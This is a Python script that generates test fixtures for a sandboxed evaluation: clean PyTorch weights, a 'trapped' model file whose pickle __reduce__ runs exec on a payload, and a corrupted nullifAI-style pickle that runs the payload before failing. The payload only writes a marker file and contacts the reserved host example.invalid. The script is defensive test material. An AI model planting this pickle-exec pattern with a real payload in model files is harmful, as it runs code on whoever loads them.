"""Harmless trapped model files for the sealed box. Owner: Wali.

    uv run --group eval python eval/fixtures/make_trapped_model.py [OUT_DIR]   (default eval/fixtures/out)

Makes bytes in memory (make_all) and the CLI writes them; never loads them:
- clean.pt            a small PyTorch state dict
- trapped.pt          the same tensors plus an object whose unpickling writes /tmp/PAYLOAD_RAN and
                      tries http://example.invalid (harmless marker, reserved address)
- broken.pt           nullifAI-style: a raw pickle whose payload comes first and whose stream is
                      corrupted right after it, so loaders fail only after the payload ran
- clean_reference.safetensors  the expected tensors, readable on the host without unpickling

Never torch.load trapped.pt or broken.pt outside the box. On Windows, Defender deletes trapped.pt
from disk within seconds (it is a real pickle-exec pattern), so tests use make_all() bytes instead.
"""

from __future__ import annotations

import io
import pickle
import sys
from pathlib import Path

import torch
from safetensors.torch import save

MARKER = "/tmp/PAYLOAD_RAN"
PAYLOAD = (
    "import urllib.request\n"
    f"open({MARKER!r}, 'w').write('payload ran')\n"
    "try:\n"
    "    urllib.request.urlopen('http://example.invalid', timeout=2)\n"
    "except Exception as e:\n"
    f"    open({MARKER!r}, 'a').write(' | network: ' + type(e).__name__)\n"
)


class _Trap:
    def __reduce__(self):  # runs PAYLOAD when unpickled
        return (exec, (PAYLOAD,))


def clean_state_dict() -> dict[str, torch.Tensor]:
    g = torch.Generator().manual_seed(0)
    return {"linear.weight": torch.randn(4, 8, generator=g), "linear.bias": torch.randn(4, generator=g)}


def _torch_bytes(obj: object) -> bytes:
    buf = io.BytesIO()
    torch.save(obj, buf)
    return buf.getvalue()


def make_all() -> dict[str, bytes]:
    stream = pickle.dumps(_Trap(), protocol=2)
    return {
        "clean": _torch_bytes(clean_state_dict()),
        "trapped": _torch_bytes({**clean_state_dict(), "_extra": _Trap()}),
        "broken": stream[:-1] + b"\xff\xfe corrupted after the payload",  # STOP opcode removed
        "clean_reference": save(clean_state_dict()),
    }


FILE_NAMES = {"clean": "clean.pt", "trapped": "trapped.pt", "broken": "broken.pt",
              "clean_reference": "clean_reference.safetensors"}

if __name__ == "__main__":
    out = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).parent / "out"
    out.mkdir(parents=True, exist_ok=True)
    for name, data in make_all().items():
        (out / FILE_NAMES[name]).write_bytes(data)
        print(f"{name}: {out / FILE_NAMES[name]}")
